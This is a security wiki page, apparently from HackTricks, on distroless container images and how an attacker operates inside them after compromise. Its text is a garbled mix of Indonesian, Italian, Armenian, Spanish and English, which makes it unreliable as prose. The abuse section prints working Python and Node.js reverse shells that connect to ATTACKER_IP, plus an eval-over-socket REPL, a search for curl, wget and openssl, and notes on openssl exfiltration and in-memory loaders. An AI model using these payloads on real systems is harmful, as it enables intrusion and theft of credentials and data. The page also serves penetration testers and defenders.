# <span class="translation-source-anchor" id="distroless-containers"></span>Kontainer Distroless

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="panoramica"></span><span class="translation-source-anchor" id="overview"></span>Ringkasan

Citra kontainer **distroless** menyertakan **komponen runtime minimum yang diperlukan untuk menjalankan satu aplikasi tertentu**, sekaligus sengaja menghilangkan perangkat distribusi yang biasanya tersedia, seperti pengelola paket, shell, dan sekumpulan besar utilitas userland generik. Dalam praktiknya, citra distroless sering kali hanya berisi biner atau runtime aplikasi, pustaka bersama, kumpulan sertifikat, dan tata letak sistem berkas yang sangat sederhana. <sup>[[1]](#references)</sup>

Intinya bukan bahwa distroless merupakan primitif isolasi kernel yang baru. Distroless adalah **strategi desain citra**. Strategi ini mengubah apa yang tersedia **di dalam** sistem berkas kontainer, bukan cara kernel mengisolasi kontainer. Perbedaan ini penting karena distroless memperkuat keamanan lingkungan terutama dengan mengurangi hal-hal yang dapat digunakan penyerang setelah berhasil menjalankan kode. Distroless tidak menggantikan namespace, seccomp, kapabilitas, AppArmor, SELinux, atau mekanisme isolasi runtime lainnya.

## <span class="translation-source-anchor" id="perché-esiste-distroless"></span><span class="translation-source-anchor" id="why-distroless-exists"></span>Alasan Distroless Digunakan

Citra distroless terutama digunakan untuk mengurangi:

- ukuran citra
- kompleksitas operasional citra
- jumlah paket dan biner yang mungkin mengandung kerentanan
- jumlah alat pascaeksploitasi yang tersedia secara bawaan bagi penyerang

Itulah sebabnya citra distroless populer untuk deployment aplikasi produksi. Kontainer yang tidak berisi shell, pengelola paket, dan hampir tidak memiliki perangkat generik biasanya lebih mudah dikelola secara operasional dan lebih sulit disalahgunakan secara interaktif setelah disusupi.

Contoh keluarga citra bergaya distroless yang dikenal luas meliputi:

- Citra distroless Google <sup>[[1]](#references)</sup>
- Citra minimal/hardened Chainguard <sup>[[2]](#references)</sup>

Periksa tag citra yang tepat saat meninjau apakah suatu beban kerja memiliki shell. [Citra debug Google Distroless](https://github.com/GoogleContainerTools/distroless#debug-images), termasuk varian `:debug` dan `:debug-nonroot`, menyertakan shell BusyBox. Gunakan varian tersebut untuk pemecahan masalah, dan pilih citra non-debug yang sesuai untuk beban kerja produksi yang dirancang agar berjalan tanpa shell.

## <span class="translation-source-anchor" id="cosa-non-significa-distroless"></span><span class="translation-source-anchor" id="what-distroless-does-not-mean"></span>Hal yang Bukan Dimaksud dengan Distroless

Kontainer distroless **bukan berarti**:

- secara otomatis berjalan tanpa root
- secara otomatis tanpa hak istimewa
- automaticamente di sola lettura
- protetto automaticamente da seccomp, AppArmor o SELinux
- automaticamente al sicuro dall’evasione dal container

È comunque possibile eseguire un'immagine distroless con `--privileged`, la condivisione degli spazi dei nomi dell'host, bind mount pericolosi o un socket del runtime montato. In questo scenario, l’immagine può essere essenziale, ma il container può comunque essere catastroficamente insicuro. Distroless modifica la **superficie di attacco dello spazio utente**, non il **confine di fiducia del kernel**.

## <span class="translation-source-anchor" id="typical-operational-characteristics"></span>Caratteristiche operative tipiche

Quando comprometti un container distroless, la prima cosa che di solito noti è che le supposizioni comuni non sono più valide. Potrebbero non esserci `sh`, `bash`, `ls`, `id` o `cat`, e a volte nemmeno un ambiente basato su libc che si comporti come ci si aspetta dalle proprie consuete tecniche operative. Questo influisce sia sull’attacco che sulla difesa, perché la mancanza di strumenti rende diversi il debugging, la risposta agli incidenti e le attività post-sfruttamento.

Gli schemi più comuni sono:

- l'ambiente di runtime dell'applicazione esiste, ma poco altro
- I payload basati su shell non funzionano perché non c’è una shell
- i comuni comandi di enumerazione su una sola riga non funzionano perché mancano i binari di supporto
- spesso sono presenti anche protezioni del file system, come rootfs in sola lettura o `noexec` nelle posizioni tmpfs scrivibili

È questa combinazione che di solito porta a parlare di «weaponizzare distroless».

## <span class="translation-source-anchor" id="distroless-e-post-exploitation"></span><span class="translation-source-anchor" id="distroless-and-post-exploitation"></span>Distroless e post-sfruttamento

La principale sfida offensiva in un ambiente distroless non è sempre l’RCE iniziale. Spesso, ciò che conta è quello che viene dopo. Se il carico di lavoro sfruttato consente l'esecuzione di codice in un ambiente di runtime per linguaggi come Python, Node.js, Java o Go, potresti riuscire a eseguire logica arbitraria, ma non tramite i normali flussi di lavoro basati sulla shell, comuni in altri obiettivi Linux.

Ciò significa che la fase post-sfruttamento spesso si orienta in una di tre direzioni:

1. **Usa direttamente il runtime del linguaggio esistente** per enumerare l’ambiente, aprire socket, leggere file o predisporre payload aggiuntivi.
2. **Carica i tuoi strumenti in memoria** se il filesystem è di sola lettura o le posizioni scrivibili sono montate con `noexec`.
3. **Sfrutta i binari esistenti già presenti nell’immagine** se l’applicazione o le sue dipendenze includono qualcosa di inaspettatamente utile.

## <span class="translation-source-anchor" id="abuse"></span>Abuso

### <span class="translation-source-anchor" id="enumerare-il-runtime-già-disponibile"></span><span class="translation-source-anchor" id="enumerate-the-runtime-you-already-have"></span>Արդեն առկա runtime-ի թվարկում

Շատ distroless կոնտեյներներում shell չկա, բայց դրանցում կա հավելվածի runtime։ Se la destinazione è un servizio Python, Python è già presente. Se la destinazione è Node.js, Node è già presente. Questo spesso offre funzionalità sufficienti per elencare i file, leggere le variabili d'ambiente, aprire shell inverse e predisporre l'esecuzione in memoria senza mai invocare `/bin/sh`.

Պարզ օրինակ Python-ով՝

```bash
python3 - <<'PY'
import os, socket, subprocess
print("uid", os.getuid())
print("cwd", os.getcwd())
print("env keys", list(os.environ)[:20])
print("root files", os.listdir("/")[:30])
PY
```

Պարզ օրինակ Node.js-ով՝

```bash
node -e 'const fs=require("fs"); console.log(process.getuid && process.getuid()); console.log(fs.readdirSync("/").slice(0,30)); console.log(Object.keys(process.env).slice(0,20));'
```

Impact:

- միջավայրի փոփոխականների վերականգնում, որոնք հաճախ ներառում են հավատարմագրեր կամ ծառայության վերջնակետեր
- ֆայլային համակարգի թվարկում՝ առանց `/bin/ls`-ի
- գրելու ենթակա ուղիների և միացված գաղտնիքների հայտնաբերում

### <span class="translation-source-anchor" id="runtime-interattivo-senza-binsh"></span><span class="translation-source-anchor" id="interactive-runtime-without-binsh"></span>Ինտերակտիվ աշխատանք runtime-ով՝ առանց `/bin/sh`-ի

Se l’immagine non contiene `sh` o `bash`, una reverse shell classica basata su shell non funziona. In tal caso, esponi una sessione interattiva nel runtime del linguaggio installato invece di avviare una shell inesistente.

Օրինակ՝ Python-ի այս payload-ը socket-ի միջոցով վերահղում է ինտերակտիվ Python կոնսոլը՝

```bash
python3 - <<'PY'
import code, socket, sys
s = socket.create_connection(("ATTACKER_IP", 4444))
stream = s.makefile("rw", buffering=1)
sys.stdin = sys.stdout = sys.stderr = stream
code.interact(local=globals())
PY
```

L’approccio equivalente in Node.js può valutare JavaScript ricevuto tramite un socket. È un REPL JavaScript, non una shell del sistema operativo; le operazioni sul file system, sui processi e sulla rete devono essere eseguite tramite le API di Node:

```bash
node -e 'const net=require("net");const s=net.connect(4444,"ATTACKER_IP");s.on("data",d=>{try{s.write(String(eval(d.toString()))+"\n")}catch(e){s.write(String(e)+"\n")}});'
```

Entrambi gli esempi richiedono connettività in uscita e un interprete disponibile, e forniscono solo le funzionalità offerte da quell’interprete.

Se l'immagine include inaspettatamente `/bin/sh`, i classici payload shell assistiti dall'interprete restano utili. Sono mostrati separatamente perché non sono davvero privi di shell:

```bash
# Python plus an existing /bin/sh
python3 - <<'PY'
import os, pty, socket
s = socket.create_connection(("ATTACKER_IP", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
PY

# Node.js plus an existing /bin/sh
node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(4444,"ATTACKER_IP",()=>{const p=cp.spawn("/bin/sh",[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});'
```

Il vecchio schema Python del ciclo di comandi è utile anche quando è disponibile `/bin/sh`, ma usare una PTY interattiva è scomodo. Qui viene mantenuto, rendendo esplicita la dipendenza effettiva: `subprocess.run(..., shell=True)` invoca la shell di sistema e quindi **non** è una tecnica che evita la shell.

```bash
python3 -c '
import subprocess
while True:
    cmd = input("sh> ")
    if cmd.strip() in ("exit", "quit"):
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(result.stdout, end="")
    print(result.stderr, end="")
'
```

### <span class="translation-source-anchor" id="esempio-completo-loop-di-comandi-python-senza-shell"></span><span class="translation-source-anchor" id="full-example-no-shell-python-command-loop"></span>Ամբողջական օրինակ․ Python-ով հրամանների ցիկլ՝ առանց shell-ի

Se l’immagine include Python ma non dispone affatto di una shell, un REPL Python locale può comunque consentire di esaminare il file system, l’ambiente e la rete:

```bash
python3 - <<'PY'
namespace = {}
while True:
    source = input("py> ")
    if source.strip() in ("exit", "quit"):
        break
    try:
        result = eval(source, namespace)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        exec(source, namespace)
PY
```

Questo ciclo non invoca `/bin/sh`. Valuta direttamente espressioni e istruzioni Python, quindi le operazioni devono usare le API Python anziché i comandi della shell. Entro questo limite, può comunque offrire gran parte delle funzionalità di una shell di base: enumerazione del filesystem e dell'ambiente, accesso ai dati, attività di rete e predisposizione di payload aggiuntivi tramite il runtime installato.

### <span class="translation-source-anchor" id="esecuzione-di-strumenti-in-memoria"></span><span class="translation-source-anchor" id="in-memory-tool-execution"></span>Գործիքների կատարում հիշողության մեջ

Distroless image-ները հաճախ համակցվում են հետևյալի հետ՝

- `readOnlyRootFilesystem: true`
- գրելու ենթակա, բայց `noexec` tmpfs-ի, օրինակ՝ `/dev/shm`-ի
- փաթեթների կառավարման գործիքների բացակայության

Questa combinazione rende inaffidabili i flussi di lavoro classici basati sul «scaricare un binario su disco ed eseguirlo». In questi casi, le tecniche di esecuzione in memoria diventano la principale alternativa.

La página específica sobre ello es:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Las técnicas más relevantes que se describen allí son:

- `memfd_create` + `execve` mediante entornos de ejecución de scripts <sup>[[4]](#references)</sup>
- DDexec / EverythingExec
- memexec
- memdlopen

Per un servizio Python, Node.js o PHP, il punto d’ingresso può essere un bug dell’applicazione, come un’iniezione di template, una contaminazione dei prototipi o una valutazione non sicura. Se consente di eseguire codice all'interno del processo, una tecnica con `/proc/self/mem` può eseguire un loader senza usare una shell né un file eseguibile su disco. Questa rimane un’esecuzione con l’identità del processo del container; per evadere dal container è necessaria una vulnerabilità separata nel runtime o nel confine dell’host. Consulta le [tecniche per sistemi di sola lettura, noexec e distroless](../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/README.md) per i prerequisiti.

### <span class="translation-source-anchor" id="binari-già-presenti-nellimmagine"></span>Existing Binaries Already in the Image

Alcune immagini distroless contengono ancora binari necessari al loro funzionamento che diventano utili dopo una compromissione. Un esempio osservato spesso è `openssl`, perché talvolta le applicazioni ne hanno bisogno per attività legate alla crittografia o a TLS.

Un patrón de búsqueda rápido es:

```bash
find / -type f \( -name openssl -o -name busybox -o -name wget -o -name curl \) 2>/dev/null
```

Se `openssl` è presente, potrebbe essere utilizzato per:

- conexiones TLS salientes
- exfiltración de datos a través de un canal de salida permitido
- preparación de datos de carga útil mediante bloques codificados o cifrados

L’uso improprio specifico dipende da ciò che è effettivamente installato, ma l’idea generale è che distroless non significa «nessuno strumento», bensì «molti meno strumenti rispetto a un’immagine di distribuzione normale».

## <span class="translation-source-anchor" id="verifiche"></span><span class="translation-source-anchor" id="checks"></span>Comprobaciones

L'obiettivo di questi controlli è determinare se l'immagine sia davvero distroless nella pratica e quali binari di runtime o ausiliari siano ancora disponibili per lo sfruttamento successivo.

```bash
find / -maxdepth 2 -type f 2>/dev/null | head -n 100          # Very small rootfs is common in distroless images
which sh bash ash busybox python python3 node java 2>/dev/null   # Identify which runtime or shell primitives exist
cat /etc/os-release 2>/dev/null                                # Often missing or minimal
mount | grep -E ' /( |$)|/dev/shm'                             # Check for read-only rootfs and writable tmpfs
```

Qué resulta interesante en este caso:

- Se non è disponibile una shell, ma è presente un runtime come Python o Node, dopo lo sfruttamento si dovrebbe passare all'esecuzione tramite runtime.
- Se il filesystem root è in sola lettura e `/dev/shm` è scrivibile ma ha l'opzione `noexec`, le tecniche di esecuzione in memoria diventano molto più rilevanti.
- Se sono presenti binari helper come `openssl`, `busybox` o `java`, potrebbero offrire funzionalità sufficienti per ottenere ulteriore accesso.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Impostazioni predefinite del runtime

| Stile dell'immagine / della piattaforma | Stato predefinito | Comportamento tipico | Indebolimenti manuali comuni |
| --- | --- | --- | --- |
| Immagini in stile distroless di Google | Userland minimale per progettazione | Nessuna shell, nessun gestore di pacchetti: solo dipendenze dell'applicazione e del runtime | aggiungere livelli di debug, shell sidecar, copiare busybox o altri strumenti |
| Immagini minimal di Chainguard | Userland minimale per progettazione | Superficie dei pacchetti ridotta, spesso incentrata su un singolo runtime o servizio | usare `:latest-dev` o varianti di debug, copiare strumenti durante la build |
| Carichi di lavoro Kubernetes che usano immagini distroless | Dipende dalla configurazione del Pod | Distroless riguarda solo lo userland; il livello di sicurezza del Pod dipende comunque dalla specifica del Pod e dalle impostazioni predefinite del runtime | aggiungere container di debug effimeri, mount dell'host, impostazioni del Pod con privilegi |
| Docker / Podman che eseguono immagini distroless | Dipende dai flag di esecuzione | Filesystem minimale, ma la sicurezza del runtime dipende comunque dai flag e dalla configurazione del daemon | `--privileged`, condivisione dei namespace dell'host, mount del socket del runtime, bind mount dell'host scrivibili |

Il punto chiave è che distroless è una **proprietà dell'immagine**, non una protezione del runtime. Il suo valore deriva dalla riduzione di ciò che è disponibile nel filesystem dopo una compromissione. Le build multistadio sono un metodo comune per tenere gli strumenti di build fuori dall'immagine finale. <sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="related-pages"></span>Pagine correlate

Per i bypass del filesystem e dell’esecuzione in memoria, spesso necessari negli ambienti distroless:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Per gli abusi del runtime dei container, dei socket e dei mount che si applicano ancora ai workload distroless:

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [GoogleContainerTools - immagini di container Distroless](https://github.com/GoogleContainerTools/distroless)
- [2] [Documentazione di Chainguard Images](https://edu.chainguard.dev/chainguard/chainguard-images/)
- [3] [Docker Docs - Multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [4] [`memfd_create(2)` - pagina del manuale Linux](https://man7.org/linux/man-pages/man2/memfd_create.2.html)

{{#include ../../../banners/hacktricks-training.md}}
